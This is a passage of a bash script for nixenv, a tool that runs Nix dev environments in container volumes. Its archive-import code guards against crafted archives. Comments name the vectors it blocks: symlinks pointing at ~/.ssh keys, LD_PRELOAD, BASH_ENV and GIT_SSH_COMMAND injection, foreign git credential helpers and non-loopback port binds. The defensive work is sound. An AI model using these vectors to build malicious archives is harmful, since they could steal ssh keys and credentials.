# bind loopback only. Anything else could publish a service on your LAN.
safe_port_spec() {
  case "$1" in
    *[!0-9.:]*) return 1;;
    *:*:*:*) return 1;;
    127.0.0.1:[0-9]*:[0-9]*) return 0;;
    *:*:*) return 1;;                      # any other bind address
    [0-9]*:[0-9]*) return 0;;              # host:container — cmd_run publishes as given…
    [0-9]*) return 0;;
  esac
  return 1
}

# Ask a yes/no question on the terminal. Returns 1 (no) when there's no TTY —
# a non-interactive import must never grant something by default.
stdin_is_tty() { [ -t 0 ]; }
confirm_tty() {
  stdin_is_tty || return 1
  printf '%s [y/N] ' "$1"
  local ans=""; read -r ans || true
  case "$ans" in [yY]|[yY][eE][sS]) return 0;; esac
  return 1
}

# Bring an archive's project files in WITHOUT trusting them. They decide how
# the container is CREATED on this host, and the archive may be someone else's:
#   * regular files with plain relative paths only — a symlinked meta file
#     (hosts.extra -> ~/.ssh/id_…) would get bind-mounted into the container.
#     Content is copied with `cat` into a fresh file, so no link or mode survives;
#   * files regenerated here (EXPORT_SKIP_PATHS) are ignored even if present;
#   * extra-parameters, deploy_ssh_config, deploy_gitconfig, deploy_known_hosts,
#     ssh/authorized_keys.extra, env → shown and applied only after an interactive
#     yes (import_gated); otherwise parked as <file>.imported;
#   * ports             → loopback-only specs kept, anything binding another
#                         address dropped (bare host:container → 127.0.0.1:…);
#   * unrestricted      → honoured only after an interactive yes; --yes does
#                         NOT accept it, and without a TTY the project stays
#                         restricted;
#   * allowed_hosts / deploy_hosts / ssh_hosts → each entry re-validated;
#   * app_mount / flake_dir → validated like the commands that write them;
#   * home/.gitconfig.identity → rebuilt from name + email only;
#     home/.git-credentials → credential-store lines only, mode 600;
#     home/.gitconfig.credentials → rewritten by us (no foreign helper);
#   * anything else (accept-from, hosts.extra, the seed's dotfiles…) is copied;
#     accept-from is re-validated where it is used (project_accept_from).
import_meta_files() {
  local meta="$1" pdir="$2" name="$3" rel src dst line spec kept dropped gname gemail
  # Symlinks and other non-regular files never come in — a symlinked
  # hosts.extra -> ~/.ssh/id_… would be bind-mounted into the container.
  ( cd "$meta" && find . ! -type f ! -type d ) | sed 's#^\./##' | while IFS= read -r rel; do
    warn "archive meta/$rel is not a regular file (symlink?) — ignored"
  done
  while IFS= read -r rel; do
    [ -n "$rel" ] || continue
    # Paths become paths under <project>/: plain names only, no '..'.
    case "/$rel/" in
      */../*|*/./*|*[!a-zA-Z0-9._/@+-]*) warn "archive meta/$rel has an unsafe path — ignored"; continue;;
    esac
    path_in_list "$rel" "$EXPORT_SKIP_PATHS" && continue   # regenerated here
    src="$meta/$rel"; dst="$pdir/$rel"
    mkdir -p "$(dirname "$dst")"
    case "$rel" in
      extra-parameters)
        import_gated "$src" "$dst" "$name" "extra engine parameters (they change how the container is created and can grant root on the engine host)";;
      deploy_ssh_config|deploy_gitconfig)
        import_gated "$src" "$dst" "$name" "$rel (it runs inside the deploy container, which holds your ssh agent)";;
      deploy_known_hosts)
        import_gated "$src" "$dst" "$name" "deploy_known_hosts (pre-trusted server host keys for deploy)";;
      ssh/authorized_keys.extra)
        import_gated "$src" "$dst" "$name" "extra authorized ssh keys (they can log into the project container)";;
      env)
        import_gated "$src" "$dst" "$name" "environment variables for the project AND deploy containers (LD_PRELOAD, BASH_ENV, GIT_SSH_COMMAND… run code next to your ssh agent)"
        chmod 600 "$dst" "$dst.imported" 2>/dev/null || true;;
      ports)
        kept=""; dropped=""
        while IFS= read -r line || [ -n "$line" ]; do
          spec="$(printf '%s' "${line%%#*}" | tr -d '[:space:]')"
          [ -n "$spec" ] || continue
          if safe_port_spec "$spec"; then
            case "$spec" in [0-9]*:[0-9]*) case "$spec" in *:*:*) ;; *) spec="127.0.0.1:$spec";; esac;; esac
            kept="$kept$spec
"
          else
            dropped="$dropped $spec"
          fi
        done < "$src"
        if [ -n "$dropped" ]; then
          warn "dropped port specs that bind beyond loopback:$dropped"
          echo "    (re-add deliberately with '$0 expose $name <spec>' if you want them)"
        fi
        printf '%s' "$kept" > "$dst"; chmod 0644 "$dst";;
      unrestricted)
        warn "this archive turns egress restriction OFF for '$name'"
        if confirm_tty "Import '$name' UNRESTRICTED (full network access)?"; then
          : > "$dst"
        else
          log "keeping '$name' restricted (lift it later with '$0 restrict $name off')"
        fi;;
      allowed_hosts|deploy_hosts|ssh_hosts)
        : > "$dst"
        while IFS= read -r line || [ -n "$line" ]; do
          spec="$(printf '%s' "${line%%#*}" | tr -d '[:space:]')"
          [ -n "$spec" ] || continue
          if spec="$(normalize_allowed_host "$spec")"; then
            grep -qxF "$spec" "$dst" || printf '%s\n' "$spec" >> "$dst"
          else
            warn "dropped invalid $rel entry from the archive: $line"
          fi
        done < "$src"
        chmod 0644 "$dst"
        log "$rel from the archive: $(tr '\n' ' ' < "$dst")";;
      limits)
        # Only memory=/cpus= lines with valid values come in.
        kept=""
        while IFS= read -r line || [ -n "$line" ]; do
          line="$(printf '%s' "${line%%#*}" | tr -d '[:space:]')"
          [ -n "$line" ] || continue
          if valid_limit "${line%%=*}" "${line#*=}"; then
            kept="$kept$line
"
          else
            warn "ignoring the archive's limit '$line'"
          fi
        done < "$src"
        if [ -n "$kept" ]; then printf '%s' "$kept" > "$dst"; fi;;
      app_mount)
        spec="$(tr -d '[:space:]' < "$src")"
        if [ -n "$spec" ] && ! valid_app_mount "$spec"; then
          warn "ignoring the archive's app path — using /app"; continue
        fi
        printf '%s' "$spec" > "$dst";;
      flake_dir)
        spec="$(tr -d '[:space:]' < "$src")"
        case "$spec" in
          /*|*..*|*[!a-zA-Z0-9._/-]*) warn "ignoring the archive's flake dir '$spec'"; continue;;
        esac
        printf '%s' "$spec" > "$dst";;
      home/.gitconfig.identity)
        # Rebuilt from name + email only: the file is included by every git
        # config, deploy's too, and a crafted one could add a credential helper.
        gname="$(sed -n 's/^[[:space:]]*name[[:space:]]*=[[:space:]]*//p' "$src" | head -n 1)"
        gemail="$(sed -n 's/^[[:space:]]*email[[:space:]]*=[[:space:]]*//p' "$src" | head -n 1)"
        case "$gname$gemail" in
          *[\"\\\[\]\;#]*) warn "ignoring the archive's git identity (unexpected characters)"; continue;;
        esac
        [ -n "$gname$gemail" ] || continue
        printf '[user]\n\tname = %s\n\temail = %s\n' "$gname" "$gemail" > "$dst"
        ok "git identity from the archive → $gname <$gemail>";;
      home/.git-credentials)
        # Data only: keep credential-store lines, nothing else.
        grep -E '^https?://[^[:space:]]+@[^[:space:]/]+' "$src" > "$dst" || : > "$dst"
        chmod 600 "$dst";;
      home/.gitconfig.credentials)
        # Ours to write, never theirs: a helper here would run on every fetch.
        printf '[credential]\n\thelper = store\n' > "$dst";;
      home/.ssh/*)
        cat "$src" > "$dst"; chmod 700 "$(dirname "$dst")"; chmod 600 "$dst";;
      *)
        cat "$src" > "$dst"; chmod 0644 "$dst";;
    esac
  done <<EOF
$( # ._<file>: AppleDouble metadata from an archive made by macOS tar, not data.
   cd "$meta" && find . -type f ! -name '._*' | sed 's#^\./##' | LC_ALL=C sort )
EOF
}

# Bring in a file that changes how a container is created, who can log in, or
# what runs next to your agent: shown, then applied only after an interactive
# yes (--yes does NOT grant it; no TTY = parked as <file>.imported).
# A comments-only file carries nothing and is copied as-is.
import_gated() {
  local src="$1" dst="$2" name="$3" what="$4"
  if [ -z "$(sed 's/#.*//' "$src" | tr -d '[:space:]')" ]; then
    cat "$src" > "$dst"; return 0
  fi
  warn "the archive carries $what:"
  sed 's/#.*//' "$src" | grep -v '^[[:space:]]*$' | head -n 20 | sed 's/^/      /'
  if confirm_tty "Apply it to '$name'?"; then
    cat "$src" > "$dst"
    ok "applied ${dst#"$PROJECTS_DIR/"}"
  else
    cat "$src" > "$dst.imported"
    echo "    NOT applied. Review $dst.imported, then: mv $dst.imported $dst"
  fi
}

cmd_import() {
  require_engine
  local arc="" newname="" force=0 assume_yes=0
  while [ "$#" -gt 0 ]; do
    case "$1" in
      --force) force=1;;
      --yes|-y) assume_yes=1;;
      -*) die "unknown option: $1";;
      *) if [ -z "$arc" ]; then arc="$1"; else newname="$1"; fi;;
    esac
    shift
  done
  [ -n "$arc" ] || die "usage: $0 import <archive.tar> [new-name] [--force] [--yes]"
  [ -f "$arc" ] || die "no such archive: $arc"

  # The whole archive is unpacked first, so the stage needs about its own size.
  # Not /tmp: it is often a small tmpfs (Debian 13 makes it half the RAM) and a
  # --with-home archive is gigabytes. 700: the archive may carry credentials.
  mkdir -p "$IMPORT_DIR" && chmod 700 "$IMPORT_DIR" \
    || die "cannot create $IMPORT_DIR"
  local stage; stage="$(mktemp -d "$IMPORT_DIR/import.XXXXXX")" \
    || die "cannot create a staging dir in $IMPORT_DIR"
  # shellcheck disable=SC2064
  trap "rm -rf '$stage'" EXIT
  local need_kb free_kb
  need_kb="$(du -k "$arc" 2>/dev/null | cut -f1)"
  free_kb="$(df -Pk "$stage" 2>/dev/null | awk 'NR==2 {print $4}')"
  if [ -n "$need_kb" ] && [ -n "$free_kb" ] && [ "$free_kb" -lt "$need_kb" ]; then
    die "not enough space to unpack $arc in $IMPORT_DIR: needs $((need_kb / 1024)) MB, $((free_kb / 1024)) MB free.
       Point IMPORT_DIR at a disk with room, e.g.: IMPORT_DIR=/data/nixenv-import $0 import $arc"
  fi
  # --no-same-owner: the archive's uids mean nothing here. tar's own message
  # is the diagnosis (truncated copy, full disk, not a tar), so show it.
  local tar_err
  if ! tar_err="$(tar -xf "$arc" -C "$stage" --no-same-owner 2>&1)"; then
    die "could not extract $arc into $IMPORT_DIR:
$(printf '%s\n' "$tar_err" | tail -n 5 | sed 's/^/       /')"
  fi
  local root="$stage/nixenv-export"
  [ -f "$root/manifest" ] || die "not a nixenv export (no manifest): $arc"
  [ "$(manifest_get "$root/manifest" nixenv-export)" = "1" ] \
    || die "not a nixenv export (bad manifest): $arc"

  local name; name="${newname:-$(manifest_get "$root/manifest" project)}"
  [ -n "$name" ] || die "manifest has no project name and none was given"
  # The name comes from an untrusted archive and becomes a path and a container
  # name, so validate it exactly as 'init' would.
  case "$name" in */*|.|..|"") die "invalid project name from archive: '$name'";; esac
  case "$name" in *[!a-zA-Z0-9._-]*) die "invalid project name: '$name'";; esac

  local pdir; pdir="$(project_dir "$name")"
  if [ -d "$pdir" ]; then
    # Say WHERE the name came from: "pick another name" reads as nonsense when
    # the user just passed one.
    local src_of_name="from the archive"
    [ -n "$newname" ] && src_of_name="the name you gave"
    if [ "$force" != 1 ]; then
      die "project '$name' already exists ($src_of_name). Either:
       $0 import $arc <a-different-name>
       $0 delete $name          # then re-import
       $0 import $arc $name --force   # OVERWRITES its volumes"
    fi
    # --force here is as destructive as `delete`: the restore wipes each volume
    # before untarring. `delete` confirms, so this must too.
    warn "'$name' already exists — --force will REPLACE its app/databases volumes"
    echo "    existing data in $(app_volume "$name") and $(db_volume "$name") is lost"
    echo "    (the home volume is $( [ -f "$root/volumes/home.tar.gz" ] && echo "replaced too" || echo "left alone"))"
    echo "    (the deploy state volume is $( [ -f "$root/volumes/deploy.tar.gz" ] && echo "replaced too" || echo "left alone"))"
    if [ "$assume_yes" != 1 ]; then
      printf 'Proceed? [y/N] '
      local ans=""; read -r ans || true
      case "$ans" in
        [yY]|[yY][eE][sS]) ;;
        *) warn "Aborted — nothing changed"; rm -rf "$stage"; trap - EXIT; return 0 ;;
      esac
    fi
  fi

  log "Importing '$name' (exported $(manifest_get "$root/manifest" created) by nixenv $(manifest_get "$root/manifest" version))"
  mkdir -p "$pdir/home"

  import_meta_files "$root/meta" "$pdir" "$name"

  # Machine-specific state is REGENERATED, never restored: passwd/group/shadow
  # from this uid, and a fresh free port (the exported one may be taken here).
  write_passwd_files "$pdir"
  local port; port="$(project_port "$name")"

  # An archive WITHOUT a home volume is the normal case — export omits it unless
  # --with-home, so the archive carries no ssh keys or git credentials. Build a
  # fresh home here instead: skeleton dotfiles plus a git identity. This must run
  # BEFORE ensure_volumes, which seeds the home volume from <project>/home — do
  # it after and the volume is seeded from an empty directory.
  # (if/fi, not `[ ] && var=1`: a false test returns 1 and trips set -e.)
  local has_home=0
  if [ -f "$root/volumes/home.tar.gz" ]; then
    has_home=1
  else
    log "No home volume in the archive — seeding a fresh one"
    seed_project_home "$pdir"   # no-clobber: the archive's seed files win
    [ -f "$pdir/home/.gitconfig.identity" ] || configure_git_identity "$pdir"
  fi
  ensure_volumes "$name"

  local v vol
  for v in app home databases deploy; do
    [ -f "$root/volumes/$v.tar.gz" ] || continue
    case "$v" in
      app)       vol="$(app_volume "$name")";;
      home)      vol="$(home_volume "$name")";;
      databases) vol="$(db_volume "$name")";;
      # Not made by ensure_volumes (only 'deploy' creates it) — create it here.
      deploy)    vol="$(deploy_volume "$name")"
                 vol_exists "$vol" || "$ENGINE" volume create "$vol" >/dev/null \
                   || die "could not create $vol";;
    esac
    log "Restoring $vol"
    # -u 0 then chown: the archive's files carry the EXPORTING machine's uid, and
    # ensure_volumes only chowns when the root isn't already ours — so without
    # this an import across machines leaves every file unwritable.
    "$ENGINE" run --rm -u 0 -v "$vol":/dst -v "$root/volumes":/in:ro \
      "$(img "$RUNTIME_IMAGE")" \
      sh -c 'set -e; rm -rf /dst/* /dst/.[!.]* /dst/..?* 2>/dev/null || true
             tar -C /dst -xvzf "/in/'"$v"'.tar.gz"
             chown -R '"$(id -u):$(id -g)"' /dst' \
      | progress_count "restoring $v" \
      || die "failed to restore $vol"
  done

  # Defence in depth for archives made before export learned to refuse these.
  local leak; leak="$(app_git_embedded_creds "$name")"
  if [ -n "$leak" ]; then
    warn "the imported .git/config embedded credentials — removing them"
    app_scrub_git_creds "$name"
  fi

  # A fresh home has no ~/.git-credentials, so an https remote would prompt on
  # every fetch. The clone URL is only knowable once the app volume is restored,
  # which is after ensure_volumes seeded the home volume — hence sync_home_files.
  if [ "$has_home" != 1 ]; then
    local origin; origin="$(app_git_remote "$name")"
    case "$origin" in
      http://*|https://*)
        log "Project clones over HTTPS — credentials are needed to fetch/push"
        configure_git_credentials "$pdir" "$origin"
        sync_home_files "$name" .git-credentials .gitconfig.credentials .gitconfig
        ;;
    esac
  fi

  write_extra_parameters "$name"
  write_env_scaffold "$name"
  write_host_ssh_config "$name"
  rm -rf "$stage"; trap - EXIT

  ok "Imported as '$name'"
  echo "   ssh:    host port $port  (freshly assigned — the exported one is not reused)"
  echo "   repo → $(project_app_mount "$name")"
  if [ -f "$root/volumes/deploy.tar.gz" ]; then
    echo "   deploy state → /deploy in '$0 deploy $name'  (volume $(deploy_volume "$name"))"
  fi
  if is_restricted "$name"; then
    echo "   egress→ RESTRICTED (allowed: $(tr '\n' ' ' < "$pdir/allowed_hosts" 2>/dev/null))"
  fi
  if [ "$has_home" != 1 ]; then
    echo
    warn "the home volume was not in the archive — a fresh one was created"
    echo "   git identity: written to $pdir/home/.gitconfig.identity"
    echo "   ssh keys:     none. For git-over-ssh, add a key inside the project:"
    echo "                 $0 ssh $name   then   ssh-keygen -t ed25519"
    echo "   https auth:   asked for above when the remote is https; otherwise"
    echo "                 re-run '$0 init $name <https-clone-url>' to store a token."
  fi
  echo
  log "next: $0 build            # once per machine, if the shared store is missing"
  log "      $0 build $name      # the project's own flake"
  log "      $0 start $name"
}

# =============================================================================
#        (e.g. .nixenv/home/.config/nvim/init.lua), which win over the skeleton.
#   Any file it overwrites is backed up in the volume at
#   ~/.nixenv/home-backups/<timestamp> first. Also refreshes the host seed so a
#   future from-empty re-seed carries the same skeleton.
# =============================================================================
cmd_sync_home() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 sync-home <project>"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  resolve_engine

  local pdir homev appv
  pdir="$(project_dir "$name")"; homev="$(home_volume "$name")"; appv="$(app_volume "$name")"
  [ -d "$pdir" ]      || die "unknown project '$name' — run '$0 init $name' first"
  [ -d "$HOME_SKEL" ] || die "no home skeleton at $HOME_SKEL"

  # 1. Refresh the HOST seed (overwrite managed dotfiles; git identity/creds are
  #    NOT part of the skeleton, so they're left alone).
  cp -R "$HOME_SKEL/." "$pdir/home/" 2>/dev/null || true
  chmod 700 "$pdir/home/.ssh" 2>/dev/null || true
  find "$pdir/home/.ssh" -type f -exec chmod 600 {} \; 2>/dev/null || true

  log "This refreshes '$name' home config, layering:"
  echo "   1. embedded skeleton:"
  ( cd "$HOME_SKEL" && find . -type f | sed 's#^\./#        ~/#' | sort )
  echo "   2. per-project overrides from <repo>/.nixenv/home/  (if present, win over 1)"
  warn "Matching files in the home volume will be OVERWRITTEN (backed up first)."
  warn "Installed nvim plugins, shell history, and git credentials are untouched."
  printf 'Proceed? [y/N] '
  local ans=""; read -r ans || true
  case "$ans" in [yY]|[yY][eE][sS]) ;; *) warn "Aborted — nothing changed"; return 0 ;; esac

  ensure_volumes "$name"   # create + seed if the volume is new/empty

  # 2. Layer skeleton then repo overrides into the volume AS THE APP USER (your
  #    uid, like the project container): every file written is yours, with no
  #    chown step to forget. Back up each file about to be overwritten (original
  #    version, once), then copy each source in order. The app volume is mounted
  #    read-only so /app/.nixenv/home/ can override.
  local uid gid ts; uid="$(id -u)"; gid="$(id -g)"; ts="$(date +%Y%m%d-%H%M%S)"
  # Repair first: an older sync copied as root and could leave root-owned files,
  # which the app user cannot overwrite. Re-own ONLY what isn't ours; nothing is
  # copied as root. Same userns as the project container, so on rootless podman
  # "our uid" means the same thing inside and out.
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__synchome-$name" >/dev/null 2>&1 || true
  "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__synchome-$name" -u 0 $(engine_userns) \
    -v "$homev":/home/"$APP_USER" -e NIXUID="$uid" -e NIXGID="$gid" \
    "$(img "$RUNTIME_IMAGE")" sh -c '
      find "/home/'"$APP_USER"'" \( ! -user "$NIXUID" -o ! -group "$NIXGID" \) \
        -exec chown -h "$NIXUID:$NIXGID" {} + 2>/dev/null || true
    ' >/dev/null 2>&1 || warn "could not check ownership in '$homev' — files owned by root will be skipped"
  local harden; harden=($(container_hardening_args))
  "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__synchome-$name" \
    --user "$uid:$gid" $(engine_userns) ${harden[@]+"${harden[@]}"} \
    -v "$homev":/home/"$APP_USER" -v "$HOME_SKEL":/seed:ro -v "$appv":/app:ro \
    -e H=/home/"$APP_USER" -e TS="$ts" \
    "$(img "$RUNTIME_IMAGE")" sh -c '
      set -e
      bk="$H/.nixenv/home-backups/$TS"
      for src in /seed /app/.nixenv/home; do
        [ -d "$src" ] || continue
        ( cd "$src" && find . -type f ) | while IFS= read -r f; do
          rel=${f#./}
          # Back up the ORIGINAL file once (skip if an earlier layer already did).
          if [ -e "$H/$rel" ] && [ ! -e "$bk/$rel" ]; then
            mkdir -p "$bk/$(dirname "$rel")"
            cp -p "$H/$rel" "$bk/$rel"
          fi
        done
        # Not cp -a: ownership is NOT preserved, files belong to whoever copies.
        cp -R --preserve=mode,timestamps "$src"/. "$H"/
      done
      if [ -d "$H/.ssh" ]; then
        chmod 700 "$H/.ssh"
        find "$H/.ssh" -type f -exec chmod 600 {} +
      fi
    ' >/dev/null || die "home sync failed for '$name' (see the error above)"

  ok "Home config refreshed for '$name'"
  echo "   backup of overwritten files → ~/.nixenv/home-backups/$ts  (in the home volume)"
  echo "   open a new shell / relaunch 'nvim' to pick up the changes"
}

# =============================================================================
# logs — follow the service container logs (sshd / runit output)
# =============================================================================
cmd_logs() {
  require_engine
  local name="${1:-}"; [ -n "$name" ] || die "usage: $0 logs <project>"
  exec "$ENGINE" logs -f "$(container_name "$name")"
}

# =============================================================================
# update — refresh flake.lock then rebuild into the volume
# =============================================================================
cmd_update() {
  require_engine
  [ -f "$FLAKE_DIR/flake.nix" ] || die "no flake.nix in $FLAKE_DIR"
  log "Updating flake.lock in $FLAKE_DIR"
  ensure_volume
  ensure_builder_usable
  ensure_github_token
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__update" >/dev/null 2>&1 || true
  # The store volume, not the image's throwaway /nix: the inputs fetched here
  # are the ones the build below needs, so they are downloaded (and looked up
  # through the GitHub API) once.
  run_builder base "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__update" \
    -v "$NIX_VOLUME":/nix \
    -v "$FLAKE_DIR":/flake -w /flake \
    -e NIX_CONFIG="$(nix_config)" \
    "$(img "$BUILDER_IMAGE")" nix flake update \
    || die "updating the shared toolchain's flake.lock failed"
  cmd_build
}

# =============================================================================
# status — show context + volume + profile state
# =============================================================================
cmd_status() {
  ok "Context materialised at $CONTEXT_DIR"
  require_engine
  if volume_exists; then
    ok "Volume '$NIX_VOLUME' exists"
    "$ENGINE" volume inspect "$NIX_VOLUME" --format '   mountpoint: {{.Mountpoint}}'
    echo "   store size: $(store_size)"
    if store_is_populated; then ok "Shared profile present at $PROFILE"; else warn "Shared profile not built yet"; fi

    # Per-project profiles (built by 'build <project>'). Listed with a health
    # check so a broken/collected one is obvious without digging in the store.
    local profs
    profs="$("$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$RUNTIME_IMAGE")" \
      sh -c 'ls -1 /nix/var/nix/profiles/ 2>/dev/null | grep "^proj-" | grep -v -- "-link$"' 2>/dev/null || true)"
    if [ -n "$profs" ]; then
      log "Project profiles:"
      local p n
      for p in $profs; do
        n="$("$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$RUNTIME_IMAGE")" \
          sh -c "ls -1 /nix/var/nix/profiles/$p/bin 2>/dev/null | wc -l" 2>/dev/null | tr -d ' ')"
        if [ "${n:-0}" -gt 0 ] 2>/dev/null; then
          printf '   ✓ %-24s %s binaries\n' "${p#proj-}" "$n"
        else
          printf '   ✗ %-24s empty — rebuild: %s build %s\n' "${p#proj-}" "$0" "${p#proj-}"
        fi
      done
    fi
  else
    warn "Volume '$NIX_VOLUME' does not exist (run '$0 build')"
  fi
}

# =============================================================================
# gc — garbage-collect the shared store: delete every path not reachable from a
#      live profile (the base + each proj-<name>), and drop old generations.
#      Reclaims the space left by packages you removed from a flake.
#   usage: gc [--dry-run]
# =============================================================================
cmd_gc() {
  require_engine
  volume_exists || die "volume '$NIX_VOLUME' does not exist (nothing to collect)"
  local dry=0
  case "${1:-}" in
    ""|--delete) ;;
    --dry-run|-n) dry=1;;
    *) die "usage: $0 gc [--dry-run]";;
  esac

  # Measure with the RUNTIME image, never the builder: the builder's userland
  # lives IN the store we're about to collect, so its du/tail can vanish
  # mid-run. debian carries its own /bin and is unaffected.
  local before; before="$(store_size)"
  log "Store size before: $before"

  # A RUNNING container executes binaries from the store paths it was started
  # with. If a rebuild has since moved its profile forward, those older paths are
  # unreachable — collecting them would break the running container.
  local running
  running="$("$ENGINE" ps --format '{{.Names}}' | grep "^${CONTAINER_PREFIX}-" || true)"
  if [ -n "$running" ] && [ "$dry" != 1 ]; then
    warn "these containers are running and may reference paths being collected:"
    printf '   %s\n' $running
    warn "stop them first ('$0 stop <project>') for a clean sweep, or restart them after"
    printf 'Continue anyway? [y/N] '
    local ans=""; read -r ans || true
    case "$ans" in [yY]|[yY][eE][sS]) ;; *) warn "Aborted"; return 0;; esac
  fi

  if [ "$dry" = 1 ]; then
    log "Dry run — nothing will be deleted"
    "$ENGINE" run --rm -v "$NIX_VOLUME":/nix \
      -e NIX_CONFIG="$(nix_config_local)" "$(img "$BUILDER_IMAGE")" \
      nix-collect-garbage --dry-run 2>&1 | tail -20   # piped on the HOST, safe
    return 0
  fi

  # Pin the builder's own toolchain first: the volume IS the builder image's
  # /nix, so without roots a collect deletes the very tools the next build needs.
  ensure_builder_usable
  protect_builder_toolchain

  # Optimise BEFORE collecting, while the builder's own tools are still present;
  # afterwards the shell may have lost binaries the GC removed. No pipes here
  # for the same reason (`| tail` would break once coreutils is collected).
  log "Hardlinking identical files"
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix \
    -e NIX_CONFIG="$(nix_config_local)" "$(img "$BUILDER_IMAGE")" \
    nix store optimise >/dev/null 2>&1 || warn "store optimise failed (continuing)"

  log "Collecting garbage (keeping the base + every proj-* profile)"
  "$ENGINE" run --rm -v "$NIX_VOLUME":/nix \
    -e NIX_CONFIG="$(nix_config_local)" "$(img "$BUILDER_IMAGE")" \
    nix-collect-garbage -d || warn "garbage collection reported errors"

  local after; after="$(store_size)"
  ok "Store size: $before → $after"

  # The GC can remove paths the BUILDER image itself was seeded with (they are
  # not GC roots). Verify the store can still build, and say plainly how to fix
  # it if not, rather than letting the next 'build' fail mysteriously.
  if ! "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" \
        nix --version >/dev/null 2>&1; then
    warn "nix itself is no longer usable from the store volume"
    warn "run '$0 clean' then '$0 build' to recreate it"
  fi
  store_is_populated || warn "the shared profile is gone — run '$0 build'"
  [ -n "$running" ] && warn "restart running projects so they use the current store paths"
  return 0
}

# =============================================================================
# clean — remove the standalone volume (deletes the shared store)
# =============================================================================
cmd_clean() {
  require_engine
  volume_exists || { warn "Volume '$NIX_VOLUME' does not exist"; return 0; }
  read -r -p "Remove volume '$NIX_VOLUME' and all shared packages? [y/N] " ans
  case "$ans" in
    [yY]*) "$ENGINE" volume rm "$NIX_VOLUME" >/dev/null && ok "Removed volume '$NIX_VOLUME'";;
    *) warn "Aborted";;
  esac
}

# =============================================================================
# install / uninstall — put this self-contained script on the global PATH
# =============================================================================
cmd_install() {
  local dir name src dest
  dir="${INSTALL_DIR:-/usr/local/bin}"
  name="${INSTALL_NAME:-nixenv}"
  src="$SCRIPT_DIR/$(basename "${BASH_SOURCE[0]}")"
  dest="$dir/$name"

  [ -f "$src" ] || die "cannot locate this script at $src"

  # Running FROM a Homebrew prefix means brew already put us on PATH. Copying
  # ourselves elsewhere would leave a second, never-upgraded nixenv that shadows
  # (or is shadowed by) the managed one depending on PATH order.
  case "$SCRIPT_DIR" in
    /opt/homebrew/*|/usr/local/Cellar/*|/opt/homebrew/Cellar/*|/home/linuxbrew/*)
      die "installed via Homebrew — already on PATH; upgrade with 'brew upgrade $name'";;
  esac

  if [ -e "$dest" ] && [ "$src" -ef "$dest" ]; then
    ok "Already installed at $dest"
    return 0
  fi

  log "Installing $src → $dest"
  # Mode 0755 (a+rx): a script must be READABLE to run, so +x alone (which can
  # leave 0711) is not enough for other users.
  if mkdir -p "$dir" 2>/dev/null && [ -w "$dir" ]; then
    cp "$src" "$dest" && chmod 0755 "$dest"
  elif command -v sudo >/dev/null 2>&1; then
    warn "no write access to $dir — using sudo"
    sudo mkdir -p "$dir" && sudo cp "$src" "$dest" && sudo chmod 0755 "$dest"
  else
    die "cannot write to $dir and sudo not available (set INSTALL_DIR to a writable dir)"
  fi

  [ -r "$dest" ] && [ -x "$dest" ] || warn "installed but not readable+executable — run: chmod 0755 $dest"
  ok "Installed as '$name' in $dir"
  case ":$PATH:" in
    *":$dir:"*) ;;
    *) warn "$dir is not on your PATH — add: export PATH=\"$dir:\$PATH\"";;
  esac
  log "Now run: $name --help"
}

cmd_uninstall() {
  local dest="${INSTALL_DIR:-/usr/local/bin}/${INSTALL_NAME:-nixenv}"
  [ -e "$dest" ] || { warn "not installed at $dest"; return 0; }
  log "Removing $dest"
  if [ -w "$(dirname "$dest")" ]; then
    rm -f "$dest"
  elif command -v sudo >/dev/null 2>&1; then
    sudo rm -f "$dest"
  else
    die "cannot remove $dest (no write access, no sudo)"
  fi
  ok "Uninstalled $dest"
}

usage() {
  cat <<EOF
nixenv.sh $NIXENV_VERSION — self-contained shared Nix dev environment in a Docker volume

Usage: $0 <command> [args]

On every run the embedded context (flake.nix, Dockerfile, entrypoint, home
skeleton) is written to \$CONTEXT_DIR and the build runs from there.

Commands:
  build                     (Re)write context, then download all flake deps
                            into the volume '$NIX_VOLUME'
  build <project> [--dir=P] Build the project's OWN flake into a per-project
                            profile, layered on top of the base. Default reads
                            flake.nix from the repo root; --dir=P copies a whole
                            folder (flake.nix + local deps it references).
                            --dir is REMEMBERED per project, so later rebuilds
                            are just 'build <project>'; --dir= (empty) clears it.
                            '# nixenv:allow' / '# nixenv:app-path' lines in the
                            flake's header are offered, applied only on a yes
  init <project> [git-url] [--branch=<name>] [--template=<name|url|path>]
       [--build] [--unrestricted] [--allow=host,…] [--app-path=/path] [--yes] [--force]
                            Fails if <project> already exists (--force re-runs
                            the scaffold, keeping volumes and the SSH port).
                            Scaffold <project>/home + the <project>_app volume;
                            prompts for git name/email; clones git-url if given
                            (the forge domain is auto-added to allowed_hosts).
                            --branch=<name> clones that branch (or tag) instead
                            of the repository's default one.
                            --template=<t> installs a ready-to-run stack: ONE
                            file that becomes the project's flake.nix, declaring
                            the toolchain + a startup hook that installs the app
                            on first 'start'. Short names resolve against
                            TEMPLATE_BASE; URLs and local paths also work.
                            Official: wordpress, cloudflare. Mutually exclusive
                            with git-url; asks to confirm unless --yes.
                            Egress restriction is ON by default (see 'restrict');
                            --unrestricted opts this project out.
                            --allow=a.com,b.com pre-validates egress hosts (same
                            syntax as 'allow'; repeatable).
                            --build also builds the project's flake.
                            --app-path=/path mounts the code volume there instead
                            of /app (stored in <project>/app_mount)
  start <project> [-v]      Start the project as a background service (sshd under
                            runit) and print a short summary; -v prints every
                            step and the full details  (alias: run)
  ssh <project>             SSH into the running service (auto-starts it)
  shell <project>           Interactive zsh via the engine's 'exec' (no SSH key)
  expose <project> <port>…  Publish extra port(s) (e.g. 8080 or 3000:3000),
                            stored in <project>/ports; restarts to apply
  limits <project> [memory=<size>] [cpus=<n>] | off
                            Memory/CPU limits for the container (e.g. memory=4g
                            cpus=2), stored in <project>/limits; no argument
                            shows them; restarts a running project to apply
  host <project> <name:ip>… Append /etc/hosts entries (e.g. db:10.0.0.5) to
                            <project>/hosts.extra; the entrypoint merges that file
                            into /etc/hosts at start. Edit the file by hand too.
